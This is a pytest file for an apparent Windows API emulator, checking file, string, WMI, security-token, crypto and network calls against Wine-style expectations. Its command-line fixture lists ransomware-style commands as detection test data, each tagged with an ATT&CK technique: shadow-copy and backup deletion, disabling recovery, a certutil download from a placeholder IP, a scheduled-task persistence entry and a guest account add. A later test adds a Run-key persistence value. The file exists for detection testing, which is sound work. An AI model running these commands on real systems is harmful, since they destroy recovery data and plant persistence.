def test_the_only_thread_of_a_program_is_in_the_snapshot(tmp_path: Path) -> None:
    """The program has made no second thread, and the walk ends after the first."""
    system = machine(tmp_path, "emu-pe-x86_64/netwin.O1.exe")[1]
    entry = filled(system, 28)
    assert call(system, "Thread32First", 0x900, entry)[0] == 1
    assert int.from_bytes(system.engine.read(entry + 8, 4), "little") == system.main_thread
    assert call(system, "Thread32Next", 0x900, entry) == (0, 18)


def test_a_directory_of_the_made_up_disk_is_listed(system: Process) -> None:
    """kernel32/tests/file.c (test_FindFirstFileA): the root lists without `.`; a missing
    file is error 2 and so is a trailing backslash; a missing directory is error 3; a walk
    ends with error 18. A deleted file is gone from the next listing."""
    data, invalid = filled(system, 600), (1 << 64) - 1
    handle = call(system, "FindFirstFileA", text(system, "C:\\*", False), data)[0]
    assert isinstance(handle, int) and handle != invalid
    names = [held(system, data + 44)]
    while call(system, "FindNextFileA", handle, data)[0] == 1:
        names.append(held(system, data + 44))
    assert "." not in names and "users" in [name.lower() for name in names]
    assert call(system, "FindNextFileA", handle, data) == (0, 18)
    assert call(system, "FindFirstFileA", text(system, "C:\\nope.xyz", False), data) == (invalid, 2)
    assert call(system, "FindFirstFileA", text(system, "C:\\", False), data) == (invalid, 2)
    assert call(system, "FindFirstFileA", text(system, "C:\\nul\\*", False), data) == (invalid, 3)
    documents = "C:\\Users\\m.keller\\Documents\\"
    handle = call(system, "FindFirstFileW", text(system, documents + "*.*", True), data)[0]
    assert system.engine.read(data + 44, 4) == b".\0\0\0"
    assert int.from_bytes(system.engine.read(data, 4), "little") == 0x10
    sizes = {}
    while call(system, "FindNextFileW", handle, data)[0] == 1:
        name = bytes(system.engine.read(data + 44, 80)).decode("utf-16-le").split("\0", 1)[0]
        sizes[name] = int.from_bytes(system.engine.read(data + 32, 4), "little")
    assert sizes[".."] == 0 and sizes["notes.txt"] > 0 and "budget 2024.xlsx" in sizes
    notes = text(system, documents + "notes.txt", False)
    opened = call(system, "CreateFileA", notes, 0x80000000, 1, 0, 3, 0, 0)[0]
    read = filled(system, 4)
    assert call(system, "ReadFile", opened, data, 16, read, 0)[0] == 1
    assert system.engine.read(data, 16) == b"A made-up file o"
    assert call(system, "DeleteFileA", notes)[0] == 1
    assert call(system, "GetFileAttributesA", notes) == (0xFFFFFFFF, 2)
    only = text(system, documents + "*.txt", False)
    assert call(system, "FindFirstFileA", only, data) == (invalid, 2)
    assert call(system, "closesocket", 0x55)[0] == 0


def test_nobody_holds_a_file_and_the_network_lists_nothing(system: Process) -> None:
    """rstrtmgr/tests/rstrtmgr.c shape: a session starts, files register, the list is empty.
    iphlpapi: no size is error 87 and an empty ARP table is error 232."""
    session, names, out = filled(system, 4), system.allocate(8), filled(system, 12)
    assert call(system, "RmStartSession", session, 0, filled(system, 80))[0] == 0
    system.put(names, text(system, "C:\\data.db", True), 8)
    before = len(system.engine.events)
    assert call(system, "RmRegisterResources", 1, 1, names, 0, 0, 0, 0)[0] == 0
    assert "C:\\data.db" in system.engine.events[before].detail
    assert call(system, "RmGetList", 1, out, out + 4, 0, out + 8)[0] == 0
    assert system.engine.read(out, 12) == bytes(12)
    assert call(system, "RmEndSession", 1)[0] == 0
    assert call(system, "GetIpNetTable", 0, 0, 0)[0] == 87
    assert call(system, "GetIpNetTable", 0, out, 0)[0] == 232
    assert call(system, "NetShareEnum", 0, 1, out, MINUS, out + 8, out + 8, 0)[0] == 0


def test_a_file_is_cut_where_its_handle_stands(system: Process) -> None:
    """kernel32/tests/file.c shape: SetEndOfFile cuts at the position; the attributes record
    carries the size; attributes of a missing file are error 2."""
    path = text(system, "C:\\Users\\m.keller\\cut.bin", False)
    handle = call(system, "CreateFileA", path, 0xC0000000, 0, 0, 2, 0, 0)[0]
    data, done = filled(system, 100), filled(system, 4)
    assert call(system, "WriteFile", handle, data, 100, done, 0)[0] == 1
    assert call(system, "SetFilePointer", handle, 40, 0, 0)[0] == 40
    assert call(system, "SetEndOfFile", handle)[0] == 1
    record = filled(system, 36)
    assert call(system, "GetFileAttributesExA", path, 0, record)[0] == 1
    assert int.from_bytes(system.engine.read(record + 32, 4), "little") == 40
    assert call(system, "SetFileAttributesA", path, 2)[0] == 1
    missing = text(system, "C:\\none.bin", False)
    assert call(system, "SetFileAttributesA", missing, 2) == (0, 2)
    assert call(system, "GetFileAttributesExA", missing, 0, record) == (0, 2)


def test_the_machine_knows_its_own_name_and_address(system: Process) -> None:
    """ws2_32/tests/sock.c (test_gethostname): nowhere to put the name, or too little room,
    is WSAEFAULT; the name then resolves to one address of four bytes; a stranger's does not."""
    at = filled(system, 64)
    assert call(system, "gethostname", 0, 64) == (MINUS, 10014)
    assert call(system, "gethostname", at, 2) == (MINUS, 10014)
    assert call(system, "gethostname", at, 64)[0] == 0
    entry = call(system, "gethostbyname", at)[0]
    assert isinstance(entry, int) and entry
    kind, length = (int.from_bytes(system.engine.read(entry + 16 + n, 2), "little") for n in (0, 2))
    assert (kind, length) == (2, 4)
    first = int.from_bytes(system.engine.read(entry + 24, 8), "little")
    assert int.from_bytes(system.engine.read(first, 8), "little")
    assert int.from_bytes(system.engine.read(first + 8, 8), "little") == 0
    assert call(system, "gethostbyname", text(system, "c2.example", False)) == (0, 11001)


def test_the_shells_string_search_finds_whatever_the_case(system: Process) -> None:
    """shlwapi/tests/string.c (test_StrStrIW shape): nothing to search for or in finds
    nothing, an empty search too; a match is the address of its start."""
    for wide, unit, suffix in ((True, 2, "W"), (False, 1, "A")):
        at = text(system, "Foo.Bar\\Program Files", wide)
        assert (
            call(system, "StrStrI" + suffix, at, text(system, "PROGRAM", wide))[0] == at + 8 * unit
        )
        assert call(system, "StrStrI" + suffix, at, text(system, "", wide))[0] == 0
        assert call(system, "StrStrI" + suffix, 0, at)[0] == 0
        assert call(system, "StrStrI" + suffix, at, 0)[0] == 0
        assert call(system, "StrStr" + suffix, at, text(system, "PROGRAM", wide))[0] == 0
        assert call(system, "StrStr" + suffix, at, text(system, "Bar", wide))[0] == at + 4 * unit
        assert (
            call(system, "StrCmpI" + suffix, at, text(system, "foo.bar\\program files", wide))[0]
            == 0
        )
    wide = text(system, "abc", True)
    assert call(system, "wcsstr", wide, text(system, "", True))[0] == wide
    assert call(system, "wcsstr", wide, text(system, "c", True))[0] == wide + 4


def test_a_wmi_context_is_made_and_what_is_put_on_it_is_recorded(system: Process) -> None:
    """wbemprox/tests/services.c shape: the context class is created by its identifier and
    SetValue of a whole number succeeds; the name and number are on the record."""
    ids, out, value = system.allocate(32), filled(system, 8), system.allocate(24)
    system.engine.write(ids, bytes.fromhex("98664b6792eed011ad7100c04fd8fdff"))
    system.engine.write(ids + 16, bytes.fromhex("74a6ac44fce8d011a07c00c04fb68820"))
    assert call(system, "CoCreateInstance", ids, 0, 1, ids + 16, out)[0] == 0
    context = int.from_bytes(system.engine.read(out, 8), "little")
    system.put(value, 3)
    system.put(value + 8, 64)
    name, before = text(system, "__ProviderArchitecture", True), len(system.engine.events)
    assert call(system, "IWbemContext::SetValue", context, name, 0, value)[0] == 0
    assert "__ProviderArchitecture = 64" in system.engine.events[before].detail


def test_a_wmi_query_gives_the_made_up_machines_rows(system: Process) -> None:
    """wbemprox/tests/query.c shape: a query gives an enumerator, Next one object then "no
    more" (1), Get a property as a BSTR and "not found" for one that is none."""
    from ouroboros.emulation.os.windows.com import made

    out, got = filled(system, 8), filled(system, 24)
    services = made(system, "IWbemServices")  # ty: ignore[invalid-argument-type]
    query = text(system, "SELECT * FROM Win32_ShadowCopy", True)
    wql = text(system, "WQL", True)
    assert call(system, "IWbemServices::ExecQuery", services, wql, query, 0x30, 0, out)[0] == 0
    rows = int.from_bytes(system.engine.read(out, 8), "little")
    assert call(system, "IEnumWbemClassObject::Next", rows, MINUS, 1, out, got)[0] == 0
    copy = int.from_bytes(system.engine.read(out, 8), "little")
    assert int.from_bytes(system.engine.read(got, 4), "little") == 1
    name = text(system, "ID", True)
    assert call(system, "IWbemClassObject::Get", copy, name, 0, got, got + 16, 0)[0] == 0
    assert int.from_bytes(system.engine.read(got, 2), "little") == 8
    at = int.from_bytes(system.engine.read(got + 8, 8), "little")
    assert bytes(system.engine.read(at, 8)).decode("utf-16-le") == "{3A7"
    assert int.from_bytes(system.engine.read(at - 4, 4), "little") == 76
    none = text(system, "Nope", True)
    assert call(system, "IWbemClassObject::Get", copy, none, 0, got, 0, 0)[0] == 0x80041002
    assert call(system, "IEnumWbemClassObject::Next", rows, MINUS, 1, out, got)[0] == 1
    empty = text(system, "SELECT * FROM Win32_Fan", True)
    assert call(system, "IWbemServices::ExecQuery", services, wql, empty, 0x30, 0, out)[0] == 0
    rows = int.from_bytes(system.engine.read(out, 8), "little")
    assert call(system, "IEnumWbemClassObject::Next", rows, MINUS, 1, out, got)[0] == 1


def test_there_is_no_file_redirection_to_turn_off(system: Process) -> None:
    """kernel32/tests/path.c shape: outside WoW64 both calls fail with error 1, and the
    program is told it is not a WoW64 one."""
    old, told = filled(system, 8), filled(system, 4)
    assert call(system, "Wow64DisableWow64FsRedirection", old) == (0, 1)
    assert call(system, "Wow64RevertWow64FsRedirection", 0) == (0, 1)
    system.put(told, 7)
    assert call(system, "IsWow64Process", MINUS, told) == (1, UNSET)
    assert int.from_bytes(system.engine.read(told, 4), "little") == 0
    assert call(system, "IsWow64Process", 0x7777, told) == (0, 6)


def test_the_programs_modules_are_listed_and_named(system: Process) -> None:
    """psapi/tests/psapi_main.c shape: module bases, names by base, a short buffer, the
    device path of the image, and handles that are none or another process's."""
    word = system.word
    bases, needed, to = filled(system, 64 * word), filled(system, 4), filled(system, 600)
    assert call(system, "EnumProcessModules", MINUS, bases, 64 * word, needed) == (1, UNSET)
    count = int.from_bytes(system.engine.read(needed, 4), "little") // word
    assert count >= 1
    first = int.from_bytes(system.engine.read(bases, word), "little")
    assert first == system.base
    name = system.path.rsplit("\\", 1)[-1]
    assert call(system, "GetModuleBaseNameW", MINUS, 0, to, 260) == (len(name), UNSET)
    assert system.text(to, True) == name
    assert call(system, "GetModuleFileNameExA", MINUS, first, to, 260)[0] == len(system.path)
    assert system.text(to, False) == system.path
    assert call(system, "GetModuleFileNameExA", MINUS, first, to, 4)[0] == 4
    assert system.text(to, False) == system.path[:3]
    assert call(system, "GetModuleBaseNameA", MINUS, 0x1234, to, 260) == (0, 6)
    assert call(system, "GetModuleInformation", MINUS, 0, to, 4) == (0, 122)
    assert call(system, "GetModuleInformation", MINUS, 0, to, 3 * word)[0] == 1
    assert int.from_bytes(system.engine.read(to, word), "little") == system.base
    assert call(system, "EnumProcessModules", 0x7777, bases, 64 * word, needed) == (0, 6)
    shell = call(system, "OpenProcess", 0x1000, 0, 3464)[0]
    assert call(system, "EnumProcessModules", shell, bases, 64 * word, needed) == (0, 299)
    length = call(system, "GetProcessImageFileNameW", shell, to, 260)[0]
    assert system.text(to, True) == "\\Device\\HarddiskVolume2\\Windows\\explorer.exe"
    assert length == len(system.text(to, True))
    assert call(system, "GetProcessImageFileNameW", shell, to, 5) == (0, 122)


def test_the_one_network_card_is_listed(system: Process) -> None:
    """iphlpapi/tests/iphlpapi.c (testGetAdaptersInfo): no size is 87, no room is 111 with
    the room needed, and then one Ethernet card with a six-byte address."""
    size, to = filled(system, 4), filled(system, 800)
    assert call(system, "GetAdaptersInfo", 0, 0)[0] == 87
    system.put(size, 0)
    assert call(system, "GetAdaptersInfo", 0, size)[0] == 111
    needed = int.from_bytes(system.engine.read(size, 4), "little")
    assert needed in (648, 704)
    assert call(system, "GetAdaptersInfo", to, size)[0] == 0
    word = system.word
    assert int.from_bytes(system.engine.read(to, word), "little") == 0  # no next card
    assert held(system, to + word + 4).startswith("{")
    assert int.from_bytes(system.engine.read(to + word + 396, 4), "little") == 6
    assert int.from_bytes(system.engine.read(to + word + 412, 4), "little") == 6
    assert held(system, to + (440 if word == 8 else 428) + word) == "192.0.2.77"


def test_a_keyed_hash_is_an_hmac_and_a_plain_provider_ignores_the_secret(system: Process) -> None:
    """bcrypt/tests/bcrypt.c (test_sha1 with the HMAC flag), on RFC 2202's second vector."""
    engine = system.engine
    at = filled(system, 0x400)
    engine.write(at + 0x100, "SHA1".encode("utf-16-le") + b"\0\0")
    engine.write(at + 0x200, b"Jefe")
    engine.write(at + 0x240, b"what do ya want for nothing?")

    def ask(name: str, *arguments: int) -> object:
        return system.functions[name][1](system, list(arguments))

    def digest(flags: int) -> bytes:
        assert ask("BCryptOpenAlgorithmProvider", at, at + 0x100, 0, flags) == 0
        provider = int.from_bytes(engine.read(at, 8), "little")
        assert ask("BCryptCreateHash", provider, at + 8, 0, 0, at + 0x200, 4, 0) == 0
        made = int.from_bytes(engine.read(at + 8, 8), "little")
        assert ask("BCryptHashData", made, at + 0x240, 28, 0) == 0
        assert ask("BCryptFinishHash", made, at + 0x300, 20, 0) == 0
        return engine.read(at + 0x300, 20)

    assert digest(8).hex() == "effcdf6ae5eb2fa2d27416d5f184df9c259a7c79"
    assert digest(0) == hashlib.sha1(b"what do ya want for nothing?").digest()


def test_a_stream_is_opened_read_written_and_closed(system: Process) -> None:
    """msvcrt/tests/file.c (test_fopen_fclose_fcloseall, test_fileops, test_fgetc)."""
    name = text(system, "C:\\Users\\m.keller\\stream.bin", False)
    assert call(system, "fopen", name, text(system, "r", False))[0] == 0  # nothing there
    assert call(system, "fopen", name, text(system, "z", False))[0] == 0  # no such mode
    stream = call(system, "fopen", name, text(system, "wb", False))[0]
    assert isinstance(stream, int) and stream
    assert call(system, "fwrite", text(system, "one\ntwo", False), 1, 7, stream)[0] == 7
    assert call(system, "ftell", stream)[0] == 7
    assert call(system, "fclose", stream)[0] == 0
    assert call(system, "fclose", stream)[0] == MINUS  # closed already
    stream = call(system, "fopen", name, text(system, "rb", False))[0]
    assert isinstance(stream, int)
    to = filled(system, 16)
    assert call(system, "fgets", to, 16, stream)[0] == to and held(system, to) == "one\n"
    assert call(system, "fread", to, 2, 4, stream)[0] == 1  # three bytes left: one whole pair
    assert call(system, "feof", stream)[0] == 1
    assert call(system, "fseek", stream, -3 & MINUS, 2)[0] == 0
    assert (call(system, "feof", stream)[0], call(system, "ftell", stream)[0]) == (0, 4)
    assert call(system, "fgets", to, 16, stream)[0] == to and held(system, to) == "two"
    assert call(system, "fgets", to, 16, stream)[0] == 0  # the end


def test_a_block_keeps_what_it_held_when_it_is_made_bigger(system: Process) -> None:
    """msvcrt/tests/heap.c: realloc of nothing makes a block, to no size frees it."""
    block = call(system, "realloc", 0, 8)[0]
    assert isinstance(block, int) and block
    system.engine.write(block, b"kept\0")
    grown = call(system, "realloc", block, 0x3000)[0]
    assert isinstance(grown, int) and grown and held(system, grown) == "kept"
    assert call(system, "realloc", grown, 0)[0] == 0


def test_a_character_is_found_in_a_wide_string(system: Process) -> None:
    """msvcrt/tests/string.c (wcschr, wcsrchr): first, last, the end itself, and not there."""
    at = text(system, "a\\b\\c", True)
    assert call(system, "wcschr", at, ord("\\"))[0] == at + 2
    assert call(system, "wcsrchr", at, ord("\\"))[0] == at + 6
    assert call(system, "wcsrchr", at, 0)[0] == at + 10
    assert call(system, "wcschr", at, ord("z"))[0] == 0


def test_memory_made_executable_is_remembered(system: Process) -> None:
    """kernel32/tests/virtual.c: the old protection is told; an unmapped address is refused."""
    at, old = system.allocate(0x1000), filled(system, 4)
    assert call(system, "VirtualProtect", at, 0x1000, 0x20, old) == (1, UNSET)
    assert int.from_bytes(system.engine.read(old, 4), "little") == 4
    assert call(system, "VirtualProtect", at, 0x1000, 4, old) == (1, UNSET)
    assert int.from_bytes(system.engine.read(old, 4), "little") == 0x40
    assert call(system, "VirtualProtect", 0x10, 0x1000, 4, old) == (0, 487)


def test_the_token_names_its_user_and_privileges_have_numbers(system: Process) -> None:
    """advapi32/tests/security.c (test_token_attr, test_lookupPrivilegeValue)."""
    out = filled(system, 8)
    assert call(system, "OpenProcessToken", MINUS, 8, out) == (1, UNSET)
    token = int.from_bytes(system.engine.read(out, 8), "little")
    needed, to = filled(system, 4), filled(system, 64)
    assert call(system, "GetTokenInformation", token, 1, 0, 0, needed) == (0, INSUFFICIENT_BUFFER)
    size = int.from_bytes(system.engine.read(needed, 4), "little")
    assert call(system, "GetTokenInformation", token, 1, to, size, needed) == (1, UNSET)
    name, domain, rooms, use = (filled(system, 64) for _ in range(4))
    system.engine.write(rooms, (32).to_bytes(4, "little") * 2)
    args = (0, to + 16, name, rooms, domain, rooms + 4, use)
    assert call(system, "LookupAccountSidA", *args) == (1, UNSET)
    assert (held(system, name), held(system, domain)) == ("m.keller", "DESKTOP-7F3K2Q1")
    assert call(system, "ConvertSidToStringSidA", to + 16, out) == (1, UNSET)
    shown = held(system, int.from_bytes(system.engine.read(out, 8), "little"))
    assert shown == "S-1-5-21-1004336348-1177238915-682003330-1001"
    assert call(system, "ConvertSidToStringSidA", 0, out) == (0, INVALID_PARAMETER)
    luid = filled(system, 8)
    debug = text(system, "sedebugprivilege", False)
    assert call(system, "LookupPrivilegeValueA", 0, debug, luid) == (1, UNSET)
    assert int.from_bytes(system.engine.read(luid, 8), "little") == 20
    unknown = text(system, "SeNoSuchPrivilege", False)
    assert call(system, "LookupPrivilegeValueA", 0, unknown, luid) == (0, 1313)


def test_a_named_mutex_is_opened_only_once_it_is_made(system: Process) -> None:
    """kernel32/tests/sync.c (test_mutex): not there, there, no name, and the wrong kind."""
    name = text(system, "ouro-parity-mutex", False)
    assert call(system, "OpenMutexA", 0x1F0001, 0, name) == (0, 2)
    made = call(system, "CreateMutexA", 0, 0, name)[0]
    assert call(system, "OpenMutexA", 0x1F0001, 0, name) == (made, UNSET)
    assert call(system, "OpenMutexA", 0x1F0001, 0, 0) == (0, INVALID_PARAMETER)
    assert call(system, "OpenEventA", 0x1F0003, 0, name) == (0, 6)


def test_access_rules_are_given_and_taken_without_error(system: Process) -> None:
    """advapi32/tests/security.c (test_GetSecurityInfo, test_SetEntriesInAclA); msvcrt time."""
    made = call(system, "CreateMutexA", 0, 0, 0)[0]
    assert isinstance(made, int)
    out = filled(system, 16)
    assert call(system, "GetSecurityInfo", made, 6, 4, 0, 0, out, 0, out + 8)[0] == 0
    acl = int.from_bytes(system.engine.read(out, 8), "little")
    assert acl and int.from_bytes(system.engine.read(out + 8, 8), "little")
    assert call(system, "SetEntriesInAclA", 0, 0, acl, out)[0] == 0
    assert int.from_bytes(system.engine.read(out, 8), "little")
    assert call(system, "SetEntriesInAclA", 0, 0, acl, 0)[0] == INVALID_PARAMETER
    assert call(system, "SetSecurityInfo", made, 6, 4, 0, 0, acl, 0)[0] == 0
    now = call(system, "time", out)[0]
    assert now == int.from_bytes(system.engine.read(out, 8), "little") > 1_700_000_000


def test_text_is_formatted_into_a_stream_and_a_c_function_is_known_by_its_library(
    system: Process,
) -> None:
    """msvcrt/tests/file.c (test_fprintf): the count written is the answer."""
    name = text(system, "C:\\Users\\m.keller\\printed.txt", False)
    stream = call(system, "fopen", name, text(system, "wb", False))[0]
    assert isinstance(stream, int)
    assert call(system, "fprintf", stream, text(system, "simple test\n", False))[0] == 12
    assert call(system, "ftell", stream)[0] == 12
    base = call(system, "LoadLibraryA", text(system, "msvcrt.dll", False))[0]
    assert isinstance(base, int)
    call(system, "GetProcAddress", base, text(system, "fprintf", False))
    assert system.import_libraries["fprintf"] == "msvcrt.dll"


def test_the_old_wide_format_takes_no_count(system: Process) -> None:
    """msvcrt/tests/printf.c (test_swprintf): the buffer, then the template."""
    to = filled(system, 64)
    assert call(system, "swprintf", to, text(system, "no count", True))[0] == 8
    assert system.engine.read(to, 18).decode("utf-16-le") == "no count\0"


def test_a_temporary_file_is_named_and_made(system: Process) -> None:
    """kernel32/tests/path.c (test_GetTempFileNameA) and file.c: prefix cut to three, hex number."""
    to, folder = filled(system, 64), text(system, "C:\\Users\\m.keller", False)
    prefix = text(system, "prefix", False)
    assert call(system, "GetTempFileNameA", folder, prefix, 0xABCD, to) == (0xABCD, UNSET)
    assert held(system, to) == "C:\\Users\\m.keller\\preABCD.tmp"
    assert call(system, "GetFileAttributesA", to)[0] == MINUS  # a number given: not made
    made = call(system, "GetTempFileNameA", folder, prefix, 0, to)[0]
    assert made and call(system, "GetFileAttributesA", to)[0] != MINUS
    opened = call(system, "CreateFileA", to, 0x80000000, 0, 0, 3, 0, 0)[0]
    times = filled(system, 24)
    assert call(system, "GetFileTime", opened, times, times + 8, times + 16) == (1, UNSET)
    assert system.engine.read(times, 8) == system.engine.read(times + 16, 8) != b"x" * 8
    assert call(system, "GetFileTime", 0xFFFF, times, 0, 0) == (0, 6)
    missing = text(system, "C:\\no\\such\\folder", False)
    assert call(system, "GetTempFileNameA", missing, prefix, 0, to) == (0, 267)


def test_a_counted_copy_pads_and_a_counted_append_ends(system: Process) -> None:
    """msvcrt/tests/string.c (strncpy, wcsncpy, strncat): no end when the count is filled."""
    to = filled(system, 16)
    assert call(system, "strncpy", to, text(system, "abcdef", False), 4)[0] == to
    assert system.engine.read(to, 6) == b"abcdxx"
    assert call(system, "strncpy", to, text(system, "ab", False), 5)[0] == to
    assert system.engine.read(to, 6) == b"ab\0\0\0x"
    assert call(system, "strncat", to, text(system, "cdef", False), 2)[0] == to
    assert held(system, to) == "abcd"
    assert call(system, "wcsncpy", to, text(system, "wide", True), 2)[0] == to
    assert system.engine.read(to, 4) == "wi".encode("utf-16-le")


WIDE_STRING = "?$basic_string@GU?$char_traits@G@std@@V?$allocator@G@2@@std@@"


def test_the_old_cpp_string_grows_is_assigned_and_is_destroyed(tmp_path: Path) -> None:
    """msvcp60/tests/string.c (test_basic_string_wchar): assign, a piece of itself, the end."""
    system = machine(tmp_path, "emu-pe-i386/win32.O1.exe")[1]  # the 32-bit names are modelled
    this = system.allocate(16)
    system.engine.reg_write("ECX", this)

    def fields() -> tuple[int, ...]:
        return tuple(
            int.from_bytes(system.engine.read(this + 4 * i, 4), "little") for i in (1, 2, 3)
        )

    source = text(system, "hello world", True)
    assert call(system, "?assign@" + WIDE_STRING + "QAEAAV12@PBGI@Z", source, 5)[0] == this
    at, size, room = fields()
    assert (size, room) == (5, 5)
    assert system.engine.read(at, 12).decode("utf-16-le") == "hello\0"
    assert call(system, "?assign@" + WIDE_STRING + "QAEAAV12@PBGI@Z", at + 2, 3)[0] == this
    at, size, _ = fields()
    assert size == 3 and system.engine.read(at, 8).decode("utf-16-le") == "ell\0"
    assert call(system, "?_Grow@" + WIDE_STRING + "AAE_NI_N@Z", 40, 0)[0] == 1
    at, size, room = fields()
    assert (size, room) == (3, 47) and system.engine.read(at, 6).decode("utf-16-le") == "ell"
    assert call(system, "?_Grow@" + WIDE_STRING + "AAE_NI_N@Z", 0, 0)[0] == 0 and fields()[1] == 0
    call(system, "??1" + WIDE_STRING + "QAE@XZ")
    assert fields() == (0, 0, 0)


def test_floating_point_is_computed_and_ftol_cuts_toward_zero(tmp_path: Path) -> None:
    # Wine: msvcrt/tests/misc.c style expectations for `_ftol`; IEEE for the arithmetic.
    from ouroboros.core import floating

    def run(name: str, *numbers: float, size: int = 8, out: int = 8) -> int | None:
        bits = [floating.encode(n, size) or 0 for n in numbers]
        return floating.operate(name, bits, [size] * len(bits), out)

    for size in (4, 8, 10):
        assert floating.decode(floating.encode(-2.5, size) or 0, size) == -2.5
    assert floating.encode(1.0, 10) == 0x3FFF << 64 | 1 << 63
    assert run("FLOAT_ADD", 1.5, 2.25) == floating.encode(3.75, 8)
    assert run("FLOAT_DIV", 1.0, 0.0) == floating.encode(float("inf"), 8)
    assert run("FLOAT_LESS", -1.0, 2.0, size=10, out=1) == 1
    assert run("FLOAT_NAN", float("nan"), out=1) == 1
    assert run("TRUNC", -3.7, out=4) == 0xFFFFFFFD
    assert run("ROUND", 2.5) == floating.encode(3.0, 8)
    assert floating.operate("INT2FLOAT", [0xFFFFFFFE], [4], 10) == floating.encode(-2.0, 10)
    assert run("TRUNC", float("nan"), out=4) is None

    system = machine(tmp_path, "emu-pe-i386/win32.O1.exe")[1]
    system.engine.reg_write("ST0", floating.encode(-300.9, 10))
    system.engine.reg_write("ST1", floating.encode(7.0, 10))
    assert call(system, "_ftol")[0] == 0xFFFFFED4
    assert system.engine.reg_read("EDX") == 0xFFFFFFFF
    assert system.engine.reg_read("ST0") == floating.encode(7.0, 10)


def test_small_blocks_share_pages_and_system_memory_is_whole_pages(system: Process) -> None:
    # Wine: kernel32/tests/heap.c and virtual.c (a heap block is its own; VirtualAlloc gives pages).
    blocks = [call(system, "malloc", 24)[0] for _ in range(200)]
    assert len(set(blocks)) == 200 and all(at % 16 == 0 for at in blocks)
    assert len({at >> 12 for at in blocks}) <= 2
    system.engine.write(blocks[0], b"x" * 24)
    call(system, "free", blocks[0])
    again = call(system, "malloc", 24)[0]
    assert again == blocks[0] and system.engine.read(again, 24) == bytes(24)
    assert call(system, "VirtualAlloc", 0, 100, 0x3000, 4)[0] % 0x1000 == 0
    assert call(system, "malloc", 0x900)[0] % 0x1000 == 0


def test_the_disk_fills_as_files_are_written_and_a_repeat_is_counted(system: Process) -> None:
    """kernel32/tests/file.c: a write that does not fit fails with ERROR_DISK_FULL (112)."""
    from ouroboros.emulation.engine import REPEATS
    from ouroboros.emulation.os.windows.winfs import FREE

    store = system.store  # ty: ignore[unresolved-attribute]
    numbers, root = filled(system, 32), text(system, "C:\\", False)
    data, name = filled(system, 0x100), text(system, "C:\\Users\\m.keller\\fill.bin", False)
    file = call(system, "CreateFileA", name, 0x40000000, 0, 0, 2, 0x80, 0)[0]
    before = store.used
    try:
        assert call(system, "WriteFile", file, data, 0x100, numbers, 0) == (1, UNSET)
        assert call(system, "GetDiskFreeSpaceExA", root, numbers, numbers + 8, numbers + 16)[0] == 1
        free = int.from_bytes(system.engine.read(numbers + 16, 8), "little")
        assert free == FREE - before - 0x100
        store.used = FREE - 0x80
        assert call(system, "WriteFile", file, data, 0x100, numbers, 0) == (0, 112)
        assert system.engine.read(numbers, 4) == bytes(4)
    finally:
        store.used = before

    engine = system.engine
    listed, saved = len(engine.events), engine.snapshot()
    for _ in range(REPEATS + 50):
        engine.emit("note", "the same thing again")
    key = (engine.cpu.pc, "note", "the same thing again")
    assert len(engine.events) == listed + REPEATS and engine.repeats[key] == REPEATS + 50
    engine.restore(saved)
    assert len(engine.events) == listed and key not in engine.repeats


def test_interlocked_numbers_a_full_path_and_the_wallpaper(system: Process) -> None:
    """kernel32/tests/sync.c (Interlocked*), path.c (GetFullPathNameA); user32/tests/sysparams.c."""
    at = filled(system, 8)
    system.engine.write(at, (5).to_bytes(4, "little"))
    assert call(system, "InterlockedIncrement", at)[0] == 6
    assert call(system, "InterlockedExchange", at, 9)[0] == 6
    assert call(system, "InterlockedExchangeAdd", at, 0xFFFFFFFF)[0] == 9
    assert call(system, "InterlockedCompareExchange", at, 1, 7)[0] == 8
    assert call(system, "InterlockedCompareExchange", at, 1, 8)[0] == 8
    assert call(system, "InterlockedDecrement", at)[0] == 0

    to, part = filled(system, 64), filled(system, 8)
    name = text(system, "notes\\a.txt", False)
    assert call(system, "GetFullPathNameA", name, 64, to, part)[0] == len(
        "C:\\Users\\m.keller\\notes\\a.txt"
    )
    assert held(system, to) == "C:\\Users\\m.keller\\notes\\a.txt"
    last = int.from_bytes(system.engine.read(part, system.word), "little")
    assert held(system, last) == "a.txt"
    assert call(system, "GetFullPathNameA", name, 4, to, part)[0] == len(held(system, to)) + 1

    picture = text(system, "C:\\Users\\m.keller\\b.bmp", True)
    seen = len(system.engine.events)
    assert call(system, "SystemParametersInfoW", 0x14, 0, picture, 1)[0] == 1
    assert system.engine.events[seen].kind == "desktop wallpaper set"
    assert call(system, "SystemParametersInfoW", 0x30, 0, picture, 0)[0] is None


RECOVERY = ("vssadmin", "wmic", "bcdedit", "wbadmin")
LINES = [
    # The command, then for each program in it the technique its rule gives.
    ("attrib +h .", [("attrib", "T1564.001")]),
    ("icacls . /grant Everyone:F /T /C /Q", [("icacls", "T1222.001")]),
    (
        "cmd.exe /c vssadmin delete shadows /all /quiet & wmic shadowcopy delete"
        " & bcdedit /set {default} recoveryenabled no & wbadmin delete catalog -quiet",
        [("cmd", "T1059.003"), *((name, "T1490") for name in RECOVERY)],
    ),
    (
        'cmd /c "schtasks /create /tn "up date" /tr c:\\a.exe /sc onlogon"',
        [("cmd", "T1059.003"), ("schtasks", "T1053.005")],
    ),
    ("certutil.exe -urlcache -split -f http://198.51.100.7/a a.exe", [("certutil", "T1105")]),
    ('"C:\\Program Files\\tool\\tool.exe" "a & b"', []),
    ("cmd /c echo a ^& b", [("cmd", "T1059.003")]),
    ("C:\\Windows\\System32\\net1.exe user guest /add", [("net1", "T1136.001")]),
]  # fmt: skip


@pytest.mark.parametrize(("line", "wanted"), LINES)
def test_a_command_line_is_read_as_cmd_reads_it(system: Process, line: str, wanted: list) -> None:
    """Wine: programs/cmd/wcmdmain.c (separators, quotes, the caret, `/c` and its quotes)."""
    from ouroboros.emulation.os.windows.cmd.rules import KIND

    seen = len(system.engine.events)
    assert call(system, "WinExec", text(system, line, False), 0)[0] == 33
    told = [event for event in system.engine.events[seen:] if event.kind == KIND]
    assert [(event.detail.split(":")[0], event.technique) for event in told] == wanted


def test_reg_add_is_done_and_an_encoded_command_is_decoded(system: Process) -> None:
    """Wine: programs/reg/add.c (the value is there afterwards). PowerShell's `-enc` is
    UTF-16 in base64."""
    import base64

    from ouroboros.emulation.os.windows.declare import encoded

    store, seen = system.store, len(system.engine.events)  # ty: ignore[unresolved-attribute]
    key = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    line = f'cmd.exe /c reg add {key} /v "up" /t REG_SZ /d "\\"C:\\a b\\x.exe\\"" /f'
    assert call(system, "system", text(system, line, False))[0] == 0
